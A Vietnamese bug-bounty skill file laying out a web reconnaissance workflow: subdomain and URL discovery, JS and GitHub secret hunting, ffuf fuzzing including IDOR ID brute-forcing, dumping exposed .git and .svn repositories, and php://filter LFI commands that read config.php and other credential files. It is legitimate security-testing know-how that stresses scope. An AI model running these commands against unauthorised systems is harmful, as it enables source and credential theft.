---
name: web2-recon
description: "Thu thập thông tin mục tiêu web để tạo danh sách máy chủ, URL và tính năng cần kiểm tra. Gồm tên miền con, DNS/HTTP, crawl, JavaScript, thư mục, cổng, bí mật và mã nguồn bị lộ; đồng thời chấm ưu tiên mục tiêu và theo dõi thay đổi. Kết quả là manh mối kiểm thử, không tự coi mọi máy chủ tìm được là thuộc phạm vi cho phép."
---

# Quy trình thu thập thông tin mục tiêu Web2

**Recon** là lập bản đồ những gì mục tiêu có: tên miền, dịch vụ, URL, công nghệ và tính năng. Mục tiêu là danh sách ưu tiên để tìm lỗi, không phải thu càng nhiều tệp càng tốt. Các lệnh mẫu được giữ nguyên để đối chiếu; áp dụng sau khi xác định phạm vi.

## Chuẩn bị một lần

```bash
# 1. Đặt Chaos API key theo tài khoản/quota thực tế tại chaos.projectdiscovery.io.
export CHAOS_API_KEY="your-key-here"
# Có thể đặt trong ~/.zshrc hoặc ~/.bashrc để giữ qua các phiên, đồng thời bảo vệ file chứa key.
echo 'export CHAOS_API_KEY="your-key-here"' >> ~/.zshrc

# 2. Cập nhật template nuclei định kỳ, nguồn gợi ý hằng tuần.
nuclei -update-templates

# 3. Cấu hình subfinder với API key cho các nguồn bổ sung.
mkdir -p ~/.config/subfinder
cat > ~/.config/subfinder/config.yaml << 'EOF'
# Nguồn gợi ý VirusTotal/SecurityTrails/Censys/Shodan; kiểm quota/giá ở thời điểm dùng.
virustotal: [YOUR_VT_KEY]
securitytrails: [YOUR_ST_KEY]
censys_apiid: YOUR_CENSYS_ID
censys_secret: YOUR_CENSYS_SECRET
shodan: [YOUR_SHODAN_KEY]
EOF

# 4. Kiểm các công cụ cần thiết đã cài.
which subfinder httpx dnsx nuclei katana waybackurls gau dalfox ffuf anew gf interactsh-client
```

## Quy tắc 5 phút

Nếu không thấy tín hiệu đáng theo sau 5 phút trên một host, chuyển sang host khác. Ví dụ: toàn 403 hoặc trang giới thiệu tĩnh; không có API; không có đường dẫn thú vị trong JavaScript; nuclei không có kết quả Medium/High; không có biểu mẫu, xác thực hoặc dữ liệu người dùng.

## Pipeline cơ bản

Chạy luồng tìm tên miền → phân giải DNS → kiểm tra HTTP/công nghệ → thu URL → quét theo mẫu. Mẫu đầu dùng tệp tạm; mẫu sau tổ chức đầu ra theo mục tiêu:

```bash
TARGET="target.com"

# Bước 0: dữ liệu CT từ crt.sh, không cần API key theo cách dùng mẫu.
curl -s "https://crt.sh/?q=%.${TARGET}&output=json" \
  | jq -r '.[].name_value' \
  | sed 's/\*\.//g' \
  | sort -u > /tmp/subs.txt
echo "[+] crt.sh: $(wc -l < /tmp/subs.txt) subdomains"

# Bước 1: Chaos API của ProjectDiscovery; độ phủ tùy mục tiêu và thời điểm.
curl -s "https://dns.projectdiscovery.io/dns/$TARGET/subdomains" \
  -H "Authorization: $CHAOS_API_KEY" \
  | jq -r '.[]' >> /tmp/subs.txt

echo "[+] Chaos returned $(wc -l < /tmp/subs.txt) subdomains"

# Bước 2: subfinder thu thụ động từ nhiều nguồn.
subfinder -d $TARGET -silent | anew /tmp/subs.txt
assetfinder --subs-only $TARGET | anew /tmp/subs.txt

echo "[+] Total subdomains after all sources: $(wc -l < /tmp/subs.txt)"

# Bước 3: phân giải DNS và đối chiếu host sống.
cat /tmp/subs.txt | dnsx -silent | httpx -silent -status-code -title -tech-detect | tee /tmp/live.txt

echo "[+] Live hosts: $(wc -l < /tmp/live.txt)"

# Bước 4: crawl URL.
cat /tmp/live.txt | awk '{print $1}' | katana -d 3 -jc -kf all -silent | anew /tmp/urls.txt

# Bước 5: Thu thập URL từng xuất hiện trước đây
echo $TARGET | waybackurls | anew /tmp/urls.txt
gau $TARGET --subs | anew /tmp/urls.txt

echo "[+] Total URLs: $(wc -l < /tmp/urls.txt)"

# Bước 6: Quét bằng Nuclei
nuclei -l /tmp/live.txt -t ~/nuclei-templates/ -severity critical,high,medium -o /tmp/nuclei.txt
```

```bash
TARGET="target.com"
RECON_DIR="recon/$TARGET"
mkdir -p $RECON_DIR

# Mọi kết quả được lưu tại đây:
/tmp/subs.txt         → $RECON_DIR/subdomains.txt
/tmp/live.txt         → $RECON_DIR/live-hosts.txt
/tmp/urls.txt         → $RECON_DIR/urls.txt
/tmp/nuclei.txt       → $RECON_DIR/nuclei.txt
```

## Chọn URL đáng kiểm tra

Ưu tiên tham số ID/user, đường dẫn tệp, URL tải về/chuyển hướng, token/key và các chức năng thay đổi dữ liệu. gf chỉ phân loại ứng viên theo mẫu, không xác minh lỗi.

```bash
# Các tham số đáng kiểm tra
cat /tmp/urls.txt | grep -E "[?&](id|user|file|path|url|redirect|next|src|token|key|api_key)=" | tee /tmp/interesting-params.txt

# Các endpoint API
cat /tmp/urls.txt | grep -E "/api/|/v1/|/v2/|/v3/|/graphql|/rest/|/gql" | tee /tmp/api-endpoints.txt

# Các endpoint tải tệp lên
cat /tmp/urls.txt | grep -E "upload|file|attachment|document|image|avatar|photo|media" | tee /tmp/uploads.txt

# Đường dẫn quản trị hoặc nội bộ
cat /tmp/urls.txt | grep -E "/admin|/internal|/debug|/test|/staging|/dev|/management|/console" | tee /tmp/admin-paths.txt

# Các endpoint xác thực
cat /tmp/urls.txt | grep -E "/oauth|/login|/auth|/sso|/saml|/oidc|/callback|/token" | tee /tmp/auth-paths.txt
```

```bash
# Cài bộ mẫu cho gf: https://github.com/tomnomnom/gf
cat /tmp/urls.txt | gf xss | tee /tmp/xss-candidates.txt
cat /tmp/urls.txt | gf ssrf | tee /tmp/ssrf-candidates.txt
cat /tmp/urls.txt | gf idor | tee /tmp/idor-candidates.txt
cat /tmp/urls.txt | gf sqli | tee /tmp/sqli-candidates.txt
cat /tmp/urls.txt | gf redirect | tee /tmp/redirect-candidates.txt
cat /tmp/urls.txt | gf lfi | tee /tmp/lfi-candidates.txt
cat /tmp/urls.txt | gf rce | tee /tmp/rce-candidates.txt

# Những nơi người dùng có thể đưa CSS vào: giao diện, trang hồ sơ, bộ hiển thị email HTML,
# trình soạn thảo văn bản có định dạng, bộ tạo PDF. gf chưa có mẫu này — hãy tìm thủ công:
cat /tmp/urls.txt | grep -iE "theme|profile|signature|customize|email|invoice|pdf|render|markdown" \
  | tee /tmp/css-injection-candidates.txt
# → Nếu tìm thấy, làm theo mục **CSS Injection** trong web2-vuln-classes
```

## Phân tích JavaScript

SecretFinder tìm dấu hiệu khóa/token; LinkFinder tìm endpoint ẩn. Tách kết quả thành manh mối rồi kiểm tra quyền hoặc tác động thực tế.

```bash
# Kích hoạt môi trường ảo venv
source ~/tools/SecretFinder/.venv/bin/activate

# Quét một tệp JS
python3 ~/tools/SecretFinder/SecretFinder.py -i "https://target.com/static/js/main.js" -o cli

# Quét tất cả URL JS tìm được khi trinh sát
cat /tmp/urls.txt | grep "\.js$" | head -50 | while read url; do
  echo "=== $url ==="
  python3 ~/tools/SecretFinder/SecretFinder.py -i "$url" -o cli 2>/dev/null
done

deactivate
```

```bash
source ~/tools/LinkFinder/.venv/bin/activate

# Một tệp JS
python3 ~/tools/LinkFinder/linkfinder.py -i "https://target.com/app.js" -o cli

# Tất cả trang (lấy các tệp JS được tham chiếu trong HTML)
python3 ~/tools/LinkFinder/linkfinder.py -i "https://target.com" -d -o cli

deactivate
```

## Tìm thư mục bằng ffuf

```bash
# Tìm thư mục trên máy chủ đang hoạt động
ffuf -u "https://target.com/FUZZ" \
     -w ~/wordlists/common.txt \
     -mc 200,201,204,301,302,307,401,403 \
     -ac \
     -t 40 \
     -o /tmp/ffuf-dirs.json

# Tìm endpoint API
ffuf -u "https://target.com/api/FUZZ" \
     -w ~/wordlists/api-endpoints.txt \
     -mc 200,201,204,301,302 \
     -ac \
     -t 20

# Dò IDOR bằng yêu cầu đã xác thực
# Tạo req.txt có header Authorization: Bearer TOKEN
ffuf -request /tmp/req.txt \
     -request-proto https \
     -w <(seq 1 10000) \
     -fc 404 \
     -ac \
     -t 10
```

## Chấm ưu tiên mục tiêu

Theo thang của tác giả: thưởng tối đa ít nhất 5.000 USD +2; trên 100.000 người dùng hoặc xử lý tiền +2; chương trình mới dưới 60 ngày +2; tính năng phức tạp API/OAuth/upload/GraphQL +1; thay đổi mã gần đây +1; chương trình riêng +1; công nghệ quen +1; có mã nguồn +1; có báo cáo cũ để học +1.

Dưới 4 thì bỏ; 4–5 chỉ theo khi không có mục tiêu tốt hơn; 6–8 dành khoảng 1–3 ngày; từ 9 có thể dành đến một tuần. Tín hiệu dừng cứng trong nguồn: thưởng dưới 500 USD; báo cáo gần đây toàn N/A/trùng; chỉ trang marketing tĩnh; công ty dưới 5 người không có doanh thu theo tiêu chí tác giả; hoặc loại trừ rõ nhóm lỗi định kiểm tra.

## Nhận diện công nghệ và chọn hướng

```bash
# Header phản hồi có thể gợi ý công nghệ phía máy chủ
curl -sI https://target.com | grep -iE "server|x-powered-by|x-aspnet|x-runtime|x-generator"

# Các dấu hiệu thường gặp:
# Server: nginx + X-Powered-By: PHP/7.4 → có thể dùng PHP ở phía máy chủ
# Server: gunicorn hoặc X-Powered-By: Express → gợi ý Python/Node.js
# X-Powered-By: ASP.NET → gợi ý .NET
# Server: Apache Tomcat → gợi ý Java
# X-Runtime: Ruby → gợi ý Ruby on Rails

# Nhận diện framework qua đường dẫn gói JS:
# /_next/static/ → gợi ý Next.js
# /static/js/main.chunk.js → gợi ý CRA (React)
# /packs/ → gợi ý Ruby on Rails + Webpacker
# /__nuxt/ → gợi ý Nuxt.js (Vue)
```

| Công nghệ | Hướng ưu tiên của tài liệu |
|---|---|
| Rails | Mass assignment rồi IDOR ở route ID. |
| Django | Quyền đối tượng ở ModelViewSet rồi template/mark_safe. |
| Flask | render_template_string/SSTI rồi tải URL bằng requests/SSRF. |
| Laravel | $fillable/mass assignment rồi ownership Eloquent. |
| Express | Prototype pollution rồi vượt đường dẫn và các trang debug. |
| Spring Boot | Actuator rồi Thymeleaf/SSTI. |
| ASP.NET | ViewState/deserialization, kể cả padding oracle khi mã hóa; rồi ReturnUrl. |
| Next.js | Server Actions/SSRF, dữ liệu và chunk _next; rồi redirect. |
| GraphQL | Schema → quyền mutation; rồi node(id:) và IDOR. |
| WordPress | SQLi plugin và xác thực REST API. |
| React/Vue/Svelte/Angular | DOM XSS qua state/router/postMessage; xem quyền chỉ kiểm tra trong JavaScript. |

Xem web2-vuln-classes ở các phần debug, padding oracle và postMessage để đi sâu.

## Theo dõi thay đổi

Nguồn minh họa theo dõi tên miền con bằng cron hằng ngày và commit GitHub để nhận diện thay đổi sớm:

```bash
#!/bin/bash
TARGET="target.com"
KNOWN="/tmp/$TARGET-subs-known.txt"

subfinder -d $TARGET -silent > /tmp/$TARGET-subs-fresh.txt
curl -s "https://dns.projectdiscovery.io/dns/$TARGET/subdomains" \
  -H "Authorization: $CHAOS_API_KEY" \
  | jq -r '.[]' >> /tmp/$TARGET-subs-fresh.txt

# So sánh với danh sách đã biết
NEW=$(comm -23 <(sort /tmp/$TARGET-subs-fresh.txt) <(sort $KNOWN 2>/dev/null))

if [ -n "$NEW" ]; then
  echo "NEW SUBDOMAINS: $NEW"
  echo "$NEW" >> $KNOWN
fi

# Đặt lịch: crontab -e → 0 8 * * * /bin/bash ~/monitors/subs-watch.sh
```

```bash
#!/bin/bash
REPO="TargetOrg/target-app"
LAST_SHA="/tmp/$REPO-last-sha.txt"

CURRENT=$(curl -s "https://api.github.com/repos/$REPO/commits?per_page=1" | jq -r '.[0].sha')
KNOWN=$(cat $LAST_SHA 2>/dev/null)

if [ "$CURRENT" != "$KNOWN" ]; then
  echo "New commit on $REPO: $CURRENT"
  echo $CURRENT > $LAST_SHA
  # Lấy danh sách tệp đã thay đổi
  curl -s "https://api.github.com/repos/$REPO/commits/$CURRENT" \
    | jq -r '.files[].filename' | grep -E "auth|middleware|route|permission|role|admin"
fi

# Đặt lịch: */30 * * * * /bin/bash ~/monitors/github-watch.sh
```

## Quét cổng

Cổng khác 80/443 có thể cho thấy dịch vụ chưa nằm trong danh sách URL. Mẫu dùng naabu và các bước kiểm tra tiếp:

```bash
# naabu — công cụ quét cổng nhanh của ProjectDiscovery
# Tìm các cổng ít thông dụng: 8080, 8443, 3000, 8888, 9000...
cat /tmp/live.txt | awk '{print $1}' | naabu -port 80,443,8080,8443,3000,4000,5000,8000,8888,9000,9090,9200,6379 -silent | tee /tmp/open-ports.txt

# Lý do cần kiểm tra: trang quản trị, dịch vụ gỡ lỗi và API nội bộ thường dùng cổng khác cổng mặc định
# Ví dụ đáng chú ý: :8080/actuator/env (Spring Boot), :9200/_cat/indices (Elasticsearch), :6379 (Redis)
```

## Tìm bí mật trong bundle JavaScript

```bash
# trufflehog — phát hiện thông tin bí mật, có sử dụng phân tích entropy
# Quét tệp JS và kho Git
pip install trufflehog3 2>/dev/null || true
trufflehog filesystem --only-verified recon/$TARGET/ 2>/dev/null

# SecretFinder — quét gói JS thủ công (đã có trong tools/)
source ~/tools/SecretFinder/.venv/bin/activate
cat /tmp/urls.txt | grep "\.js$" | head -100 | while read url; do
  python3 ~/tools/SecretFinder/SecretFinder.py -i "$url" -o cli 2>/dev/null
done
deactivate

# Tìm nhanh các mẫu phổ biến trong JS đã tải về
wget -q -r -l 1 -A "*.js" -P /tmp/js-files/ "https://$TARGET" 2>/dev/null
grep -rn "api_key\|apiKey\|client_secret\|access_token\|private_key\|AWS_SECRET\|AKIA" /tmp/js-files/ 2>/dev/null
```

Khóa trông hợp lệ chưa đủ. Cần xác minh quyền thực tế của khóa trong phạm vi được phép; tránh coi mọi chuỗi có entropy cao là bí mật hoạt động.

## Tìm thông tin công khai trên GitHub

```bash
# Tìm thông tin bí mật bị ghi cứng trên GitHub trước khi kiểm thử ứng dụng
TARGET_ORG="TargetOrgName"  # Kiểm tra tổ chức GitHub của đối tượng trong phạm vi

# Các truy vấn hữu ích (tìm trên github.com):
# org:TARGET_ORG password
# org:TARGET_ORG api_key
# org:TARGET_ORG "Authorization: Bearer"
# org:TARGET_ORG .env
# org:TARGET_ORG "BEGIN RSA PRIVATE KEY"

# Dùng gh (GitHub CLI) trên dòng lệnh:
gh search code "api_key" --owner "$TARGET_ORG" --json path,repository 2>/dev/null | jq '.'
gh search code "password" --owner "$TARGET_ORG" --json path,repository 2>/dev/null | head -20

# Dùng GitDorker nếu đã cài:
python3 ~/tools/GitDorker/GitDorker.py -t GITHUB_TOKEN -d ~/tools/GitDorker/Dorks/alldorksv3 -q "$TARGET" -org
```

## Mã nguồn và cấu hình bị lộ

Mục tiêu là chuyển từ quan sát hộp đen sang xem logic thật. Đường dẫn trả 200 hoặc chỉ liệt kê thư mục thường mới là Info/Low. Tác động tăng khi lấy được mã ứng dụng, khóa còn dùng được hoặc đường xử lý có thể khai thác. Nếu chỉ là mã framework công khai, không có bí mật/logic riêng, không nên phóng đại.

### Kiểm tra ban đầu và kho mã VCS

```bash
# Kiểm tra một lượt các đường dẫn dễ làm lộ dữ liệu trên mọi máy chủ đang hoạt động.
# Ưu tiên xem phản hồi 200 có nội dung; vẫn cần xác minh đó có phải dữ liệu thật hay trang trả về mặc định.
for host in $(awk '{print $1}' /tmp/live.txt); do
  for p in /.git/HEAD /.git/config /.svn/wc.db /.svn/entries /.hg/requires \
           /.bzr/branch-format /.DS_Store /.env /web.config /WEB-INF/web.xml \
           /application.properties /config.php.bak /backup.zip /.git/logs/HEAD; do
    code=$(curl -s -o /dev/null -w "%{http_code}" "$host$p")
    [ "$code" = "200" ] && echo "[HIT] $code  $host$p"
  done
done | tee /tmp/disclosure-hits.txt

# nuclei có các mẫu kiểm tra cho nhóm này — có thể chạy cùng lượt kiểm tra thủ công
nuclei -l /tmp/live.txt -tags exposure,config,git,backup -severity info,low,medium,high -o /tmp/exposure.txt
```

.git/.svn/.hg/.bzr có thể cho khôi phục cây mã và lịch sử commit, nơi còn bí mật đã xóa hoặc endpoint debug cũ. Phải đối chiếu nội dung, không chỉ chụp .git/HEAD trả 200.

```bash
# --- Git (thường gặp nhất) ---
# git-dumper có thể dựng lại cây tệp ngay cả khi máy chủ tắt chức năng liệt kê thư mục.
pipx install git-dumper   # Hoặc cài bằng: pip install git-dumper
git-dumper "https://target.com/.git/" /tmp/dump-target
# Sau đó tìm thông tin trong kho đã khôi phục:
cd /tmp/dump-target
git log --all --oneline                 # Kiểm tra mọi commit, kể cả những thay đổi đã bị hoàn tác
git log -p --all | grep -iE "password|secret|api[_-]?key|token|BEGIN .*PRIVATE KEY"
git show $(git rev-list --all)          # Duyệt các đối tượng Git nếu bản checkout chưa đầy đủ

# Phương án khác: GitTools — gitdumper.sh lấy các đối tượng, extractor.sh dựng lại commit
# Hữu ích khi git-dumper không xử lý được tệp index hỏng:
~/tools/GitTools/Dumper/gitdumper.sh "https://target.com/.git/" /tmp/dump-gt
~/tools/GitTools/Extractor/extractor.sh /tmp/dump-gt /tmp/dump-gt-src

# Kiểm tra trước khi tải: máy chủ có thực sự phục vụ cây pack/objects không?
curl -s "https://target.com/.git/config"            # URL kho từ xa → giúp xác nhận đây là kho thật
curl -s "https://target.com/.git/logs/HEAD"         # Nhật ký tham chiếu → lấy SHA commit cần tải

# --- Kho SVN ---
# SVN 1.7+ lưu dữ liệu trong một cơ sở dữ liệu SQLite. Tải tệp này rồi đọc các bản nội dung gốc.
curl -s "https://target.com/.svn/wc.db" -o /tmp/wc.db
sqlite3 /tmp/wc.db "SELECT local_relpath, checksum FROM NODES;"   # Danh sách tệp và mã băm của các khối nội dung
# Các đối tượng gốc nằm tại /.svn/pristine/<2-char>/<sha1>.svn-base
# SVN ≤1.6 dùng /.svn/entries (danh sách tệp dạng văn bản) và /.svn/text-base/*.svn-base
# Công cụ hỗ trợ: svn-extractor / dvcs-ripper rip-svn

# --- Kho Mercurial (.hg) và Bazaar (.bzr) ---
# Xác nhận có kho rồi tải bằng dvcs-ripper:
curl -s "https://target.com/.hg/requires"           # Dấu hiệu nhận diện hg
curl -s "https://target.com/.bzr/branch-format"     # Dấu hiệu nhận diện bzr
~/tools/dvcs-ripper/rip-hg.pl  -v -u https://target.com/.hg/
~/tools/dvcs-ripper/rip-bzr.pl -v -u https://target.com/.bzr/
```

### .DS_Store và bản sao tạm

.DS_Store có thể ghi chính xác tên tệp trong thư mục; đọc đệ quy giúp tìm trang quản trị, backup hoặc đường dẫn mà danh sách từ không đoán được.

```bash
# ds_store_exp đọc từng .DS_Store, sau đó tải và tiếp tục duyệt những tên tệp/thư mục tìm được.
pip install ds-store           # Cung cấp bộ phân tích tệp
python3 ~/tools/ds_store_exp/ds_store_exp.py "https://target.com/.DS_Store"
# Cây tệp khôi phục được lưu vào ./<target>/ — tìm thông tin đáng chú ý tại đây:
grep -rilE "backup|admin|config|\.sql|\.zip|\.bak|internal|test" ./target.com/

# Phân tích thủ công nếu chỉ có một tệp, không cần liệt kê hay duyệt đệ quy:
curl -s "https://target.com/.DS_Store" -o /tmp/dsstore && strings /tmp/dsstore | sort -u
# Mỗi tên đọc được gợi ý một tệp/thư mục cùng cấp → đưa vào lượt kiểm tra tiếp theo.
```

Tệp .bak/.swp hoặc bản sao do editor/triển khai để lại có thể được trả như văn bản, thay vì chạy qua trình thông dịch:

```bash
# Tạo danh sách ứng viên từ các đường dẫn đã biết: URL đang hoạt động và mã nguồn khôi phục được.
# Thêm đuôi sao lưu/tạm vào tên tệp đã biết, sau đó dùng ffuf kiểm tra trên máy chủ.
cat /tmp/urls.txt | unfurl paths | sort -u > /tmp/known-paths.txt

# ffuf: dò PHẦN MỞ RỘNG trên tên tệp đã biết, ví dụ config
ffuf -u "https://target.com/configFUZZ" \
     -w <(printf '%s\n' .bak .old .orig .save .swp .swo .tmp .txt '~' .1 .copy .inc .dist .sample) \
     -mc 200 -ac -t 20

# ffuf: thêm đuôi tệp nén vào tên máy chủ và tên thư mục gốc thường gặp để tìm bản sao cả website
ffuf -u "https://target.com/FUZZ" \
     -w <(for n in backup bkp www web site app source release dist html public_html "$(echo target)"; do
            for e in .zip .tar.gz .tar .rar .7z .tgz .sql .sql.gz; do echo "$n$e"; done; done) \
     -mc 200 -ac -fs 0 -t 20      # -fs 0 loại các phản hồi 200 có nội dung rỗng

# Khôi phục tệp swap của Vim: .<name>.swp → dùng vim -r để phục hồi bản gốc
curl -s "https://target.com/.index.php.swp" -o /tmp/index.php.swp && vim -r /tmp/index.php.swp

# SecLists có danh sách chuyên dụng — nên dùng khi cần kiểm tra nhiều trường hợp:
# Discovery/Web-Content/BackupFiles.fuzz.txt (mẫu FUZZ dùng để biến đổi tên tệp)
#   Discovery/Web-Content/raft-large-files.txt
ffuf -u "https://target.com/FUZZ" -w ~/wordlists/SecLists/Discovery/Web-Content/BackupFiles.fuzz.txt \
     -mc 200 -ac -fs 0 -t 30
```

### Đọc mã PHP qua điểm nhận đường dẫn

Nếu đã có LFI/file include ở page/file/template, php://filter có thể trả bản base64 của mã thay vì thực thi nó. Dùng mã thu được để xác định đường SQLi/RCE/quyền thật:

```bash
# Mã hóa Base64 tệp đích để nhận mã nguồn thay vì kết quả chạy mã.
curl -s "https://target.com/?page=php://filter/convert.base64-encode/resource=index.php" \
  | grep -oE '[A-Za-z0-9+/=]{40,}' | base64 -d        # → Nhận mã nguồn thô của index.php

# Đọc tệp cấu hình chứa thông tin đăng nhập DB hoặc API key; đây có thể là yếu tố làm tăng mức độ ảnh hưởng:
curl -s "https://target.com/?page=php://filter/convert.base64-encode/resource=config.php" \
  | grep -oE '[A-Za-z0-9+/=]{40,}' | base64 -d

# Nếu allow_url_include bật, php://filter còn có thể kết hợp thành chuỗi RCE — ghi nhận rồi kiểm tra
# thận trọng theo quy định chương trình; xem nhóm SSRF / file-include trong web2-vuln-classes.

# .phps — một số máy chủ dùng đuôi này để hiển thị mã nguồn có tô màu. Thử với những script đã biết
# tên; cách này không cần có lỗi LFI:
curl -s "https://target.com/index.phps" -o /tmp/index.phps   # Trả về mã nguồn có tô màu cú pháp
for f in index config admin login db; do
  curl -s -o /dev/null -w "%{http_code} $f.phps\n" "https://target.com/$f.phps"
done
```

### Tệp cấu hình và bí mật

Các ví dụ cần đối chiếu: .env/.env.local/.env.production có DB_PASSWORD, APP_KEY, AWS/Stripe/mail; web.config/connectionStrings.config có kết nối DB và machineKey; WEB-INF/web.xml hoặc properties có datasource/servlet; application.properties/yml có DB và Actuator; config.php/wp-config.php/configuration.php có DB, salt, khóa; appsettings.json/secrets.json có JWT/client secret; .aws/credentials/.npmrc/.dockercfg có cloud/registry token.

```bash
# Tải từng tệp ứng viên rồi tìm trong nội dung các thông tin bí mật có vẻ còn sử dụng được.
for p in /.env /web.config /WEB-INF/web.xml /application.properties /appsettings.json \
         /config.php /wp-config.php /configuration.php /.git/config; do
  body=$(curl -s "https://target.com$p")
  echo "$body" | grep -iqE "password|secret|api[_-]?key|aws|jdbc|connectionstring|begin .*private key" \
    && echo "[SECRET?] https://target.com$p"
done

# WEB-INF/web.xml được servlet container bảo vệ — thường chỉ đọc được qua lỗi
# duyệt vượt thư mục/LFI, thay vì truy cập trực tiếp. Nếu đọc được, hãy kiểm tra khả năng
# có lỗi duyệt vượt thư mục với ảnh hưởng rộng hơn việc chỉ lộ tệp cấu hình.
```

### Từ mã bị lộ đến bằng chứng lỗi

```bash
SRC=/tmp/dump-target

# 1) Tìm thông tin bí mật trong tệp đang được theo dõi VÀ lịch sử Git; xóa tệp không có nghĩa là xóa lịch sử
trufflehog filesystem --only-verified "$SRC"
git -C "$SRC" log -p --all 2>/dev/null | grep -iE "password|secret|api[_-]?key|token|AKIA|-----BEGIN"

# 2) Tìm vị trí xử lý dữ liệu nguy hiểm → xác minh dữ liệu có thể đi tới đó rồi kiểm thử trên mục tiêu
grep -rnE "eval\(|assert\(|system\(|exec\(|popen\(|unserialize\(|pickle\.loads|yaml\.load|Runtime\.exec" "$SRC"
grep -rnE "(SELECT|INSERT|UPDATE).+\\\$_(GET|POST|REQUEST)|\\.format\(.*request|f\"SELECT" "$SRC"   # Các vị trí nghi có SQLi
grep -rnE "include|require|render_template_string|fopen\(.*\\\$_" "$SRC"                            # Các vị trí nghi có LFI / SSTI

# 3) Kiểm tra khả năng vượt qua xác thực: điều kiện ghi cứng, khóa JWT yếu,
# cờ gỡ lỗi, tài khoản quản trị mặc định, danh sách IP cho phép, thiếu kiểm tra chữ ký
grep -rniE "debug *= *true|is_admin|jwt.*secret|verify=False|disable.*auth|backdoor|TODO|FIXME" "$SRC"

# 4) Tên máy chủ/endpoint nội bộ chưa có trong danh sách URL → bề mặt kiểm thử mới, có thể gồm đích SSRF
grep -rohE "https?://[a-zA-Z0-9.-]+(:[0-9]+)?(/[^\"' ]*)?" "$SRC" | sort -u
```

Thang diễn giải của nguồn là: đường dẫn 200 → Info; khôi phục toàn mã → Low; cộng khóa đã xác minh hoặc SQLi/RCE/vượt xác thực có thể tái hiện → High/Critical. Báo cáo ở mức đã chứng minh. Tài liệu dẫn ví dụ DoD `hackerone.com/reports/1624157` về .git và các trường hợp .DS_Store dẫn đến backup/debug. Không tự đặt số tiền thưởng khi chưa có nguồn.

## Kế hoạch recon 30 phút

0–5 phút: đọc trang chương trình, toàn bộ tên miền, mục bị loại, nhóm lỗi, giới hạn tốc độ và điều khoản. 5–15 phút: pipeline khám phá, tập trung host sống. 15–25 phút: gf và tham số đáng chú ý. 25–30 phút: bật proxy, đăng ký tài khoản, làm các thao tác tạo/đọc/sửa/xóa, ghi API và endpoint chưa có trong danh sách.

Sau đó ưu tiên API có ID; chức năng upload; URL nhập để tải/chuyển hướng; OAuth/đăng nhập; và luồng tiền/logic phức tạp theo bản đồ vừa tạo. Chuyển các manh mối sang bước kiểm tra có mục tiêu, thay vì chỉ tiếp tục thu thập.
